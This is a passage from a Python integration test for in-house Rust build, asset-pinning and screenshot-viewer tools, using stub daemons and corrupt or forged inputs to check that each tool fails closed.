        RUSTUP_HOME=str(real_home / ".rustup"),
        CARGO_HOME=str(real_home / ".cargo"),
        CARGO_TARGET_DIR=str(tmp_path / "ws-target"),
    )

    def _built_test_execs(troot: Path) -> list[str]:
        out: list[str] = []
        for p in troot.rglob("*"):
            if (
                p.is_file()
                and os.access(p, os.X_OK)
                and not p.name.endswith((".so", ".d"))
                and not p.name.startswith("build-script-")
            ):
                out.append(p.name)
        return sorted(set(out))

    # 1a. --fast -p core-lib builds strictly 1 test binary
    r_fast_pkg = subprocess.run([str(wbrun_bin), "cargo-test", "--fast", "-p", "core-lib"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_fast_pkg.returncode == 0, r_fast_pkg.stdout + r_fast_pkg.stderr
    built_execs_pkg = _built_test_execs(tmp_path / "ws-target")
    assert len(built_execs_pkg) == 1 and built_execs_pkg[0].startswith("core_lib-"), built_execs_pkg

    # 1b. --fast workspace default builds core-lib + game-bevy fast_smoke with fast_dev, NOT heavy_extra or game-viewer
    r_fast_ws = subprocess.run([str(wbrun_bin), "cargo-test", "--fast"], cwd=str(ws), env=dict(cargo_env, EXPECT_FAST_DEV="1"), capture_output=True, text=True)
    assert r_fast_ws.returncode == 0, r_fast_ws.stdout + r_fast_ws.stderr
    built_execs_ws = _built_test_execs(tmp_path / "ws-target")
    assert any(n.startswith("fast_smoke-") for n in built_execs_ws), built_execs_ws
    assert not any(n.startswith("heavy_extra-") for n in built_execs_ws), built_execs_ws
    assert not any(n.startswith("game_viewer-") for n in built_execs_ws), built_execs_ws

    # 1c. clippy --fast on binary-only package (-p game-viewer) and mixed (-p core-lib -p game-viewer) (F10)
    r_clip_bin = subprocess.run([str(wbrun_bin), "clippy", "--fast", "-p", "game-viewer"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_clip_bin.returncode == 0, r_clip_bin.stdout + r_clip_bin.stderr
    r_clip_mix = subprocess.run([str(wbrun_bin), "clippy", "--fast", "-p", "core-lib", "-p", "game-viewer"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_clip_mix.returncode == 0, r_clip_mix.stdout + r_clip_mix.stderr

    # 1d. Full wb-run cargo-test verifies actual nextest selection, non-default game-viewer execution, WB_NO_NEXTEST fallback, AND -p/--features doctests (F3 + Minor 2)!
    viewer_marker = tmp_path / "viewer-ran.txt"
    r_full_ok = subprocess.run([str(wbrun_bin), "cargo-test"], cwd=str(ws), env=dict(cargo_env, VIEWER_RAN_MARKER=str(viewer_marker)), capture_output=True, text=True)
    assert r_full_ok.returncode == 0, r_full_ok.stdout + r_full_ok.stderr
    assert viewer_marker.is_file() and viewer_marker.read_text(encoding="utf-8") == "ran", "non-default game-viewer must execute in full run"
    full_log_m = [tok.split("=", 1)[1] for tok in r_full_ok.stdout.split() if tok.startswith("full_log=")]
    if shutil.which("cargo-nextest", path=cargo_env["PATH"]):
        assert full_log_m and "Nextest run ID" in Path(full_log_m[0]).read_text(encoding="utf-8"), "nextest must actually be used"

    # Exercise WB_NO_NEXTEST=1 fallback independently
    viewer_marker.unlink()
    r_fb_ok = subprocess.run([str(wbrun_bin), "cargo-test"], cwd=str(ws), env=dict(cargo_env, WB_NO_NEXTEST="1", VIEWER_RAN_MARKER=str(viewer_marker)), capture_output=True, text=True)
    assert r_fb_ok.returncode == 0 and viewer_marker.is_file(), r_fb_ok.stdout + r_fb_ok.stderr

    # Feature-gated broken doctest with -p core-lib --features extra_doc_feat AND version-qualified -p core-lib@0.1.0 MUST fail!
    (ws / "crates" / "core-lib" / "src" / "lib.rs").write_text(
        NL.join([
            "/// Feature-gated doctest.",
            '#[cfg_attr(feature = "extra_doc_feat", doc = "```\\nassert_eq!(core_lib::add_one(2), 999);\\n```")]',
            "pub fn add_one(x: i32) -> i32 { x + 1 }",
            "#[cfg(test)] mod t { #[test] fn unit_ok() { assert_eq!(super::add_one(1), 2); } }",
            "",
        ]),
        encoding="utf-8",
    )
    assert subprocess.run([str(wbrun_bin), "cargo-test", "-p", "core-lib"], cwd=str(ws), env=cargo_env, capture_output=True, text=True).returncode == 0
    # Explicit --lib target MUST NOT append cargo test --doc even when doctest is broken under extra_doc_feat (F3)!
    assert subprocess.run([str(wbrun_bin), "cargo-test", "-p", "core-lib", "--lib", "--features", "extra_doc_feat"], cwd=str(ws), env=cargo_env, capture_output=True, text=True).returncode == 0
    r_feat_doc_fail = subprocess.run([str(wbrun_bin), "cargo-test", "-p", "core-lib", "--features", "extra_doc_feat"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_feat_doc_fail.returncode != 0, "doctest failure under -p core-lib --features extra_doc_feat must propagate!"
    r_ver_doc_fail = subprocess.run([str(wbrun_bin), "cargo-test", "-p", "core-lib@0.1.0", "--features", "extra_doc_feat"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_ver_doc_fail.returncode != 0, "doctest failure under version-qualified -p core-lib@0.1.0 must propagate!"

    # Proc-macro crate doctest failure MUST also propagate (F4)!
    (ws / "crates" / "pm-lib" / "src").mkdir(parents=True)
    (ws / "Cargo.toml").write_text(
        NL.join([
            "[workspace]",
            'resolver = "2"',
            'members = ["crates/core-lib", "crates/game-bevy", "crates/game-viewer", "crates/pm-lib"]',
            'default-members = ["crates/core-lib", "crates/game-bevy"]',
            "",
        ]),
        encoding="utf-8",
    )
    (ws / "crates" / "pm-lib" / "Cargo.toml").write_text(
        '[package]\nname = "pm-lib"\nversion = "0.1.0"\nedition = "2021"\n[lib]\nproc-macro = true\n',
        encoding="utf-8",
    )
    (ws / "crates" / "pm-lib" / "src" / "lib.rs").write_text(
        NL.join([
            "extern crate proc_macro;",
            "use proc_macro::TokenStream;",
            "/// ```",
            "/// assert_eq!(1, 2);",
            "/// ```",
            "#[proc_macro] pub fn my_pm(input: TokenStream) -> TokenStream { input }",
            "",
        ]),
        encoding="utf-8",
    )
    assert subprocess.run([str(wbrun_bin), "clippy", "--fast", "-p", "pm-lib"], cwd=str(ws), env=cargo_env, capture_output=True, text=True).returncode == 0
    assert subprocess.run([str(wbrun_bin), "cargo-test", "-p", "pm-lib"], cwd=str(ws), env=cargo_env, capture_output=True, text=True).returncode != 0

    # Round-2 regressions:
    # (a) Member --manifest-path crates/core-lib/Cargo.toml in full mode MUST NOT inject --workspace (sibling pm-lib has broken doctest!)
    r_member_mp = subprocess.run(
        [str(wbrun_bin), "cargo-test", "--manifest-path", str(ws / "crates" / "core-lib" / "Cargo.toml")],
        cwd=str(ws), env=cargo_env, capture_output=True, text=True,
    )
    assert r_member_mp.returncode == 0, r_member_mp.stdout + r_member_mp.stderr

    # (b) --fast --workspace --exclude game-bevy strips workspace/exclude selectors and skips excluded game-bevy in both clippy & cargo-test!
    orig_bevy_lib = (ws / "crates" / "game-bevy" / "src" / "lib.rs").read_text(encoding="utf-8")
    (ws / "crates" / "game-bevy" / "src" / "lib.rs").write_text("compile_error!(\"excluded game-bevy must not compile\");\n", encoding="utf-8")
    try:
        r_excl_clip = subprocess.run(
            [str(wbrun_bin), "clippy", "--fast", "--workspace", "--exclude", "game-bevy"],
            cwd=str(ws), env=cargo_env, capture_output=True, text=True,
        )
        assert r_excl_clip.returncode == 0, r_excl_clip.stdout + r_excl_clip.stderr
        r_excl_test = subprocess.run(
            [str(wbrun_bin), "cargo-test", "--fast", "--workspace", "--exclude", "game-bevy"],
            cwd=str(ws), env=cargo_env, capture_output=True, text=True,
        )
        assert r_excl_test.returncode == 0, r_excl_test.stdout + r_excl_test.stderr
        # Wildcard --exclude "game-*" and version-qualified -p core-lib@0.1.0 in --fast (F3), custom --profile (F2), and 0-unit-test pm-lib under nextest --no-tests=pass (F4)!
        r_glob_clip = subprocess.run(
            [str(wbrun_bin), "clippy", "--fast", "--workspace", "--exclude", "game-*"],
            cwd=str(ws), env=cargo_env, capture_output=True, text=True,
        )
        assert r_glob_clip.returncode == 0, r_glob_clip.stdout + r_glob_clip.stderr
        r_glob_test = subprocess.run(
            [str(wbrun_bin), "cargo-test", "--fast", "--workspace", "--exclude", "game-*"],
            cwd=str(ws), env=cargo_env, capture_output=True, text=True,
        )
        assert r_glob_test.returncode == 0, r_glob_test.stdout + r_glob_test.stderr
    finally:
        (ws / "crates" / "game-bevy" / "src" / "lib.rs").write_text(orig_bevy_lib, encoding="utf-8")
    r_ver_fast = subprocess.run([str(wbrun_bin), "cargo-test", "--fast", "-p", "core-lib@0.1.0"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_ver_fast.returncode == 0, r_ver_fast.stdout + r_ver_fast.stderr
    r_zero_nx = subprocess.run([str(wbrun_bin), "cargo-test", "--fast", "-p", "pm-lib"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_zero_nx.returncode == 0, r_zero_nx.stdout + r_zero_nx.stderr
    (ws / "Cargo.toml").write_text(
        (ws / "Cargo.toml").read_text(encoding="utf-8") + '\n[profile.quicktest]\ninherits = "test"\n',
        encoding="utf-8",
    )
    r_prof = subprocess.run([str(wbrun_bin), "cargo-test", "-p", "core-lib", "--profile", "quicktest"], cwd=str(ws), env=cargo_env, capture_output=True, text=True)
    assert r_prof.returncode == 0, r_prof.stdout + r_prof.stderr

    # 2. wb-pin-sync & wbverify preview-GLB rejection
    prepo = h / "code" / "pinrepo"
    (prepo / "assets" / "glb").mkdir(parents=True)
    _g(rg, prepo, env, "init", "-q", "-b", "main")
    _g(rg, prepo, env, "config", "user.email", "t@e.com")
    _g(rg, prepo, env, "config", "user.name", "T")
    glb_a = _make_glb_bytes({"asset": {"version": "2.0"}}, b"AAAA")
    glb_b = _make_glb_bytes({"asset": {"version": "2.0"}}, b"BBBB")
    (prepo / "assets" / "glb" / "a.glb").write_bytes(glb_a)
    (prepo / "assets" / "glb" / "b.glb").write_bytes(glb_b)
    pin_file = prepo / "assets" / "SHA256SUMS.pinned"
    pin_file.write_text(
        f"{_hl.sha256(glb_a).hexdigest()}  glb/a.glb\n{_hl.sha256(glb_b).hexdigest()}  glb/b.glb\n",
        encoding="utf-8",
    )
    _gac(prepo, env, "seed pins", ".")

    # Unscoped call fails closed
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo)], env=env, capture_output=True).returncode == 2
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--check"], env=env, capture_output=True).returncode == 0

    # Unapproved drift on b.glb blocks --paths glb/a.glb!
    glb_a_v2 = _make_glb_bytes({"asset": {"version": "2.0"}}, b"AAAA_V2!")
    glb_b_drift = _make_glb_bytes({"asset": {"version": "2.0"}}, b"UNAPPROVED_DRIFT")
    (prepo / "assets" / "glb" / "a.glb").write_bytes(glb_a_v2)
    (prepo / "assets" / "glb" / "b.glb").write_bytes(glb_b_drift)
    r_drift = subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--paths", "assets/glb/a.glb"], env=env, capture_output=True, text=True)
    assert r_drift.returncode == 2 and "b.glb" in r_drift.stderr, r_drift.stderr

    # Restore b.glb -> --paths assets/glb/a.glb succeeds cleanly
    (prepo / "assets" / "glb" / "b.glb").write_bytes(glb_b)
    r_sync_ok = subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--paths", "assets/glb/a.glb"], env=env, capture_output=True, text=True)
    assert r_sync_ok.returncode == 0, r_sync_ok.stderr
    assert _hl.sha256(glb_a_v2).hexdigest() in pin_file.read_text(encoding="utf-8")

    # Preview-marked GLB (including > 8 MiB oversized JSON chunk! F2) is hard-rejected by BOTH wb-pin-sync AND wbverify!
    glb_preview_big = _make_glb_bytes(
        {"asset": {"version": "2.0", "extras": {"wb_fast_dev_preview": True, "pad": "P" * (9 * 1024 * 1024)}}},
        b"PREV",
    )
    (prepo / "assets" / "glb" / "a.glb").write_bytes(glb_preview_big)
    r_prev = subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--paths", "assets/glb/a.glb"], env=env, capture_output=True, text=True)
    assert r_prev.returncode == 2 and "preview" in r_prev.stderr.lower(), r_prev.stderr
    pin_file.write_text(
        f"{_hl.sha256(glb_preview_big).hexdigest()}  glb/a.glb\n{_hl.sha256(glb_b).hexdigest()}  glb/b.glb\n",
        encoding="utf-8",
    )
    _gac(prepo, env, "sneak >8MB preview glb", ".")
    vres = _wbv.verify_committed_tree_manifests(str(prepo), rev="HEAD", verify_hashes=True)
    assert not vres["ok"] and any("wb_fast_dev_preview" in err for err in vres["errors"]), vres

    # Corrupt/truncated glTF 2.0 JSON chunk also fails closed at both gates (F2)
    corrupt_glb = b"glTF\x02\x00\x00\x00\x40\x00\x00\x00\x10\x00\x00\x00JSON{bad_json!!!!!!!"
    (prepo / "assets" / "glb" / "a.glb").write_bytes(corrupt_glb)
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--paths", "assets/glb/a.glb"], env=env, capture_output=True).returncode == 2
    pin_file.write_text(
        f"{_hl.sha256(corrupt_glb).hexdigest()}  glb/a.glb\n{_hl.sha256(glb_b).hexdigest()}  glb/b.glb\n",
        encoding="utf-8",
    )
    _gac(prepo, env, "sneak corrupt glb", ".")
    vres_corrupt = _wbv.verify_committed_tree_manifests(str(prepo), rev="HEAD", verify_hashes=True)
    assert not vres_corrupt["ok"] and any("failed preview-marker inspection" in err for err in vres_corrupt["errors"]), vres_corrupt

    # --staged hashes staged index blob cleanly, rejects unstaged drift, rejects staged deletion (F7), and handles wildcard pathspecs literally (F8)
    (prepo / "assets" / "glb" / "a.glb").write_bytes(glb_a_v2)
    _g(rg, prepo, env, "add", "assets/glb/a.glb")
    (prepo / "assets" / "glb" / "a.glb").write_bytes(glb_a)  # unstaged drift vs index!
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged"], env=env, capture_output=True).returncode == 2
    (prepo / "assets" / "glb" / "a.glb").write_bytes(glb_a_v2)
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged"], env=env, capture_output=True).returncode == 0
    _gac(prepo, env, "clean v2", ".")
    assert _wbv.verify_committed_tree_manifests(str(prepo), rev="HEAD", verify_hashes=True)["ok"]

    # Staged deletion of pinned b.glb fails closed even if working-tree manifest was edited unstaged (F5 + F7)
    _g(rg, prepo, env, "rm", "-q", "assets/glb/b.glb")
    r_del = subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged"], env=env, capture_output=True, text=True)
    assert r_del.returncode == 2 and "b.glb" in r_del.stderr, r_del.stderr
    pin_file.write_text(f"{_hl.sha256(glb_a_v2).hexdigest()}  glb/a.glb\n", encoding="utf-8")
    r_del_unstaged_m = subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged"], env=env, capture_output=True, text=True)
    assert r_del_unstaged_m.returncode == 2 and "unstaged" in r_del_unstaged_m.stderr.lower(), r_del_unstaged_m.stderr
    _g(rg, prepo, env, "reset", "-q", "--hard", "HEAD")

    # Unrelated partially-staged file outside pinned set MUST NOT block --staged (Minor 9)
    (prepo / "README.md").write_text("v1\n", encoding="utf-8")
    _g(rg, prepo, env, "add", "README.md")
    (prepo / "README.md").write_text("v2-unstaged\n", encoding="utf-8")
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged"], env=env, capture_output=True).returncode == 0
    _g(rg, prepo, env, "reset", "-q", "HEAD", "README.md")
    (prepo / "README.md").unlink()

    # Wildcard filename `[a].glb` with --staged --add-new does NOT expand to `a.glb` (F8)
    glb_wild = _make_glb_bytes({"asset": {"version": "2.0"}}, b"WILD")
    (prepo / "assets" / "glb" / "[a].glb").write_bytes(glb_wild)
    _g(rg, prepo, env, "add", ":(literal)assets/glb/[a].glb")
    assert subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged", "--add-new"], env=env, capture_output=True).returncode == 0
    _g(rg, prepo, env, "add", "assets/SHA256SUMS.pinned")
    _g(rg, prepo, env, "commit", "-q", "-m", "add literal [a].glb")
    assert "[a].glb" in pin_file.read_text(encoding="utf-8")
    assert _wbv.verify_committed_tree_manifests(str(prepo), rev="HEAD", verify_hashes=True)["ok"]

    # Self-pinning the manifest itself MUST be rejected in --paths --add-new AND manifest parsing!
    pin_before_self = pin_file.read_text(encoding="utf-8")
    r_self_pin = subprocess.run(
        [str(pinsync_bin), "--repo", str(prepo), "--paths", "assets/SHA256SUMS.pinned", "--add-new"],
        env=env, capture_output=True, text=True,
    )
    assert r_self_pin.returncode == 2 and pin_file.read_text(encoding="utf-8") == pin_before_self, r_self_pin.stderr

    # Staged deletion of the manifest itself (`git rm --cached assets/SHA256SUMS.pinned` while file remains on disk) MUST fail closed!
    _g(rg, prepo, env, "rm", "-q", "--cached", "assets/SHA256SUMS.pinned")
    assert pin_file.is_file()
    r_rm_cached_m = subprocess.run([str(pinsync_bin), "--repo", str(prepo), "--staged"], env=env, capture_output=True, text=True)
    assert r_rm_cached_m.returncode == 2, r_rm_cached_m.stdout + r_rm_cached_m.stderr
    _g(rg, prepo, env, "reset", "-q", "HEAD")

    # 3. wb-viewer UDS client: per-worktree 0700 overlay isolation, auto-start, binary-mtime restart, error propagation, stop
    wt2 = tmp_path / "pinrepo-wt2"
    _g(rg, prepo, env, "worktree", "add", "-q", "-b", "wt2", str(wt2), "main")
    v_rt = tmp_path / "viewer-rt"
    v_ov = tmp_path / "viewer-ov"
    fake_daemon = tmp_path / "fake-skyblock-viewer"
    _stub(
        fake_daemon,
        NL.join([
            "#!/usr/bin/env python3",
            "import json, os, socket, sys",
            "sock_path = os.environ['SKYFOUNDRY_VIEWER_SOCKET']",
            "bin_p = os.path.realpath(__file__)",
            "mtime_ns = os.stat(bin_p).st_mtime_ns",
            "if os.path.lexists(sock_path): os.unlink(sock_path)",
            "srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)",
            "srv.bind(sock_path)",
            "srv.listen(8)",
            "if os.environ.get('FAKE_VIEWER_ADAPTER') == 'software':",
            "    sys.stderr.write('bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", vendor: 0, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa\", backend: Vulkan }\\n')",
            "else:",
            "    sys.stderr.write('bevy_render::renderer: AdapterInfo { name: \"NVIDIA RTX 2000 Ada\", vendor: 4318, device: 1, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595\", backend: Vulkan }\\n')",
            "sys.stderr.flush()",
            "while True:",
            "    conn, _ = srv.accept()",
            "    data = b''",
            "    while not data.endswith(b'\\n'):",
            "        chk = conn.recv(4096)",
            "        if not chk: break",
            "        data += chk",
            "    req = json.loads(data.decode('utf-8'))",
            "    op = req.get('op')",
            "    if op == 'ping':",
            "        resp = {'ok': True, 'pid': os.getpid(), '_peer_pid': 999999, 'bin_mtime_ns': mtime_ns, 'adapter': 'NVIDIA RTX 2000 Ada'}",
            "    elif op == 'capture':",
            "        if req.get('shot') == 'bad_shader':",
            "            resp = {'ok': False, 'error': 'WESL unresolved import rolled back', 'rolled_back': True}",
            "        elif req.get('shot') == 'noop_write':",
            "            resp = {'ok': True, 'path': req['out'], 'pid': os.getpid(), 'elapsed_ms': 1.0}",
            "        elif req.get('shot') == 'corrupt_idat':",
            "            import struct, zlib",
            "            def _ck(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)",
            "            bad_png = b'\\x89PNG\\r\\n\\x1a\\n' + _ck(b'IHDR', struct.pack('>IIBBBBB', 4, 4, 8, 2, 0, 0, 0)) + _ck(b'IDAT', b'NOT_VALID_ZLIB') + _ck(b'IEND', b'')",
            "            with open(req['out'], 'wb') as f: f.write(bad_png)",
            "            resp = {'ok': True, 'path': req['out'], 'pid': os.getpid(), 'elapsed_ms': 1.0}",
            "        elif req.get('shot') == 'empty_zlib_idat':",
            "            import struct, zlib",
            "            def _ck(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)",
            "            bad_empty_png = b'\\x89PNG\\r\\n\\x1a\\n' + _ck(b'IHDR', struct.pack('>IIBBBBB', 4, 4, 8, 2, 0, 0, 0)) + _ck(b'IDAT', zlib.compress(b'')) + _ck(b'IEND', b'')",
            "            with open(req['out'], 'wb') as f: f.write(bad_empty_png)",
            "            resp = {'ok': True, 'path': req['out'], 'pid': os.getpid(), 'elapsed_ms': 1.0}",
            "        else:",
            "            import struct, zlib",
            "            def _ck(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)",
            "            png = b'\\x89PNG\\r\\n\\x1a\\n' + _ck(b'IHDR', struct.pack('>IIBBBBB', 4, 4, 8, 2, 0, 0, 0)) + _ck(b'IDAT', zlib.compress((b'\\x00' + b'\\x40\\x50\\x60' * 4) * 4)) + _ck(b'IEND', b'')",
            "            out_p = req['out']",
            "            with open(out_p, 'wb') as f: f.write(png)",
            "            resp = {'ok': True, 'path': out_p, 'pid': os.getpid(), 'elapsed_ms': 42.0}",
            "    elif op == 'reload':",
            "        resp = {'ok': True, 'reloaded': []}",
            "    elif op == 'shutdown':",
            "        conn.sendall((json.dumps({'ok': True}) + '\\n').encode('utf-8'))",
            "        conn.close()",
            "        srv.close()",
            "        if os.path.lexists(sock_path): os.unlink(sock_path)",
            "        sys.exit(0)",
            "    else:",
            "        resp = {'ok': False, 'error': f'unknown op {op}'}",
            "    conn.sendall((json.dumps(resp) + '\\n').encode('utf-8'))",
            "    conn.close()",
            "",
        ]),
    )
    venv = dict(
        env,
        WB_VIEWER_RUNTIME_DIR=str(v_rt),
        WB_PREVIEW_OVERLAY_ROOT=str(v_ov),
        WB_VIEWER_BIN=str(fake_daemon),
    )
    try:
        ov1 = subprocess.run([str(viewer_bin), "overlay-dir", "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        ov2 = subprocess.run([str(viewer_bin), "overlay-dir", "--repo", str(wt2)], env=venv, capture_output=True, text=True)
        assert ov1.returncode == 0 and ov2.returncode == 0
        ov1_p, ov2_p = Path(ov1.stdout.strip()), Path(ov2.stdout.strip())
        assert ov1_p != ov2_p and (ov1_p.stat().st_mode & 0o077) == 0
        (ov1_p / "iron_ingot.glb").write_bytes(b"preview1")
        assert subprocess.run([str(viewer_bin), "clear-overlay", "--repo", str(prepo)], env=venv, capture_output=True).returncode == 0
        assert not (ov1_p / "iron_ingot.glb").exists()

        # Software adapter daemon MUST be rejected fail-closed (F4)!
        r_sw = subprocess.run([str(viewer_bin), "start", "--repo", str(wt2)], env=dict(venv, FAKE_VIEWER_ADAPTER="software"), capture_output=True, text=True)
        assert r_sw.returncode == 2 and "UNVERIFIED-ADAPTER" in r_sw.stderr, r_sw.stderr

        out_png = tmp_path / "shot08.png"
        # Symlink --out destination MUST be rejected without overwriting symlink target (F9)!
        precious = tmp_path / "precious.txt"
        precious.write_text("KEEP_ME\n", encoding="utf-8")
        sym_out = tmp_path / "sym_shot.png"
        sym_out.symlink_to(precious)
        r_sym_out = subprocess.run([str(viewer_bin), "shot", "08", "--out", str(sym_out), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_sym_out.returncode == 2 and precious.read_text(encoding="utf-8") == "KEEP_ME\n"

        r_shot1 = subprocess.run([str(viewer_bin), "shot", "08", "--res", "800p", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_shot1.returncode == 0 and out_png.is_file(), r_shot1.stdout + r_shot1.stderr
        st1 = json.loads(subprocess.check_output([str(viewer_bin), "status", "--json", "--repo", str(prepo)], env=venv, text=True))
        pid1 = st1["pid"]

        # Daemon returning ok:True without writing new bytes OR writing corrupt-IDAT PNG MUST fail even when old out_png exists (F9 + Minor 8)!
        r_noop = subprocess.run([str(viewer_bin), "shot", "noop_write", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_noop.returncode != 0
        r_corrupt_png = subprocess.run([str(viewer_bin), "shot", "corrupt_idat", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_corrupt_png.returncode != 0
        good_png_bytes = out_png.read_bytes()
        r_empty_idat = subprocess.run([str(viewer_bin), "shot", "empty_zlib_idat", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_empty_idat.returncode != 0 and out_png.read_bytes() == good_png_bytes

        # Direct unit test of forged _peer_pid when SO_PEERCRED verification fails (F1)!
        wbv_cli_mod = _load_script("wbviewer_f1", viewer_bin)
        innocent_proc = subprocess.Popen(["/bin/sleep", "30"])
        forged_sock_dir = tmp_path / "forged-rt"
        forged_sock_dir.mkdir(mode=0o700)
        forged_sock = forged_sock_dir / "f.sock"
        fsrv = subprocess.Popen([
            _sys.executable, "-c",
            NL.join([
                "import json, socket, sys",
                f"sp = {str(forged_sock)!r}",
                "s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)",
                "s.bind(sp); s.listen(2)",
                "c, _ = s.accept()",
                "c.recv(1024)",
                f"c.sendall((json.dumps({{'ok': True, 'pid': {innocent_proc.pid}, '_peer_pid': {innocent_proc.pid}}}) + '\\n').encode())",
                "c.close(); s.close()",
            ]),
        ])
        try:
            deadline_fs = _tm.monotonic() + 3.0
            while not forged_sock.exists() and _tm.monotonic() < deadline_fs:
                _tm.sleep(0.02)
            # Simulate SO_PEERCRED reporting different UID -> _uds_rpc_detailed must reject before trusting forged _peer_pid!
            orig_getuid = wbv_cli_mod.os.getuid
            wbv_cli_mod.os.getuid = lambda: orig_getuid() + 1
            try:
                st_f, doc_f, kpid_f = wbv_cli_mod._uds_rpc_detailed(str(forged_sock), {"op": "ping"}, timeout_s=1.0)
            finally:
                wbv_cli_mod.os.getuid = orig_getuid
            assert st_f == "busy" and doc_f is None and kpid_f is None
            assert innocent_proc.poll() is None, "forged PID must never be signaled"
        finally:
            innocent_proc.kill(); innocent_proc.wait()
            fsrv.kill(); fsrv.wait()

        # Round-2 regressions on wb-viewer:
        # (a) Daemon unlinking socket on shutdown while staying alive + failed pidfd acquisition (EMFILE) MUST fail closed!
        linger_sock = forged_sock_dir / "linger.sock"
        lsrv = subprocess.Popen([
            _sys.executable, "-c",
            NL.join([
                "import json, os, socket, time",
                f"sp = {str(linger_sock)!r}",
                "s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)",
                "s.bind(sp); s.listen(2)",
                "c, _ = s.accept()",
                "c.recv(1024)",
                "c.sendall((json.dumps({'ok': True}) + '\\n').encode())",
                "c.close(); s.close()",
                "if os.path.lexists(sp): os.unlink(sp)",
                "time.sleep(30)",
            ]),
        ])
        try:
            dl_ls = _tm.monotonic() + 3.0
            while not linger_sock.exists() and _tm.monotonic() < dl_ls:
                _tm.sleep(0.02)
            import errno as _errno
            orig_pidfd_open = getattr(wbv_cli_mod.os, "pidfd_open", None)
            orig_peer_pidfd = getattr(wbv_cli_mod, "_try_so_peerpidfd", None)
            def _fail_emfile(*_a, **_kw):
                raise OSError(_errno.EMFILE, "simulated EMFILE")
            if orig_pidfd_open is not None:
                wbv_cli_mod.os.pidfd_open = _fail_emfile
            if orig_peer_pidfd is not None:
                wbv_cli_mod._try_so_peerpidfd = lambda _sock: (None, "unavailable")
            pidfd_called = [False]
            def _spy_pidfd_open(*_a, **_kw):
                pidfd_called[0] = True
                raise OSError(_errno.EMFILE, "simulated EMFILE")
            if orig_pidfd_open is not None:
                wbv_cli_mod.os.pidfd_open = _spy_pidfd_open
            try:
                confirmed_ok = wbv_cli_mod._shutdown_confirmed(str(linger_sock), grace_s=0.35)
            finally:
                if orig_pidfd_open is not None:
                    wbv_cli_mod.os.pidfd_open = orig_pidfd_open
                if orig_peer_pidfd is not None:
                    wbv_cli_mod._try_so_peerpidfd = orig_peer_pidfd
            assert not confirmed_ok and not pidfd_called[0] and lsrv.poll() is None, "must never fall back to PID-based pidfd_open and must fail closed"
        finally:
            lsrv.kill(); lsrv.wait()

        # (b) Drip-feeding or >1 MiB oversized RPC responses MUST abort via monotonic deadline / size cap!
        big_sock = forged_sock_dir / "big.sock"
        bsrv = subprocess.Popen([
            _sys.executable, "-c",
            NL.join([
                "import socket",
                f"sp = {str(big_sock)!r}",
                "s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)",
                "s.bind(sp); s.listen(2)",
                "c, _ = s.accept()",
                "c.recv(1024)",
                "c.sendall(b'A' * (1200 * 1024))",
                "c.close(); s.close()",
            ]),
        ])
        try:
            dl_bs = _tm.monotonic() + 3.0
            while not big_sock.exists() and _tm.monotonic() < dl_bs:
                _tm.sleep(0.02)
            st_big, doc_big, _ = wbv_cli_mod._uds_rpc_detailed(str(big_sock), {"op": "ping"}, timeout_s=1.0)
            assert st_big == "busy" and doc_big is None
        finally:
            bsrv.kill(); bsrv.wait()

        # Error propagation from rolled-back WESL error without killing daemon
        r_bad = subprocess.run([str(viewer_bin), "shot", "bad_shader", "--out", str(tmp_path / "bad.png"), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_bad.returncode != 0 and "rolled back" in r_bad.stderr.lower()

        # Pre-existing OR mid-run concurrently created unowned shot08_board directory MUST NOT be deleted (F1 + F7)!
        unowned_board = tmp_path / "shot08_board"
        unowned_board.mkdir()
        (unowned_board / "user_notes.md").write_text("DO_NOT_DELETE\n", encoding="utf-8")
        r_unowned = subprocess.run([str(viewer_bin), "shot", "08", "--res", "1080p", "--board", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_unowned.returncode != 0 and (unowned_board / "user_notes.md").read_text(encoding="utf-8") == "DO_NOT_DELETE\n"
        shutil.rmtree(unowned_board)

        race_board_gen = tmp_path / "race-art-board"
        _stub(
            race_board_gen,
            NL.join([
                "#!/usr/bin/env python3",
                "import os, sys",
                "out_idx = sys.argv.index('--out') + 1",
                "stage_out = sys.argv[out_idx]",
                "os.makedirs(stage_out, exist_ok=True)",
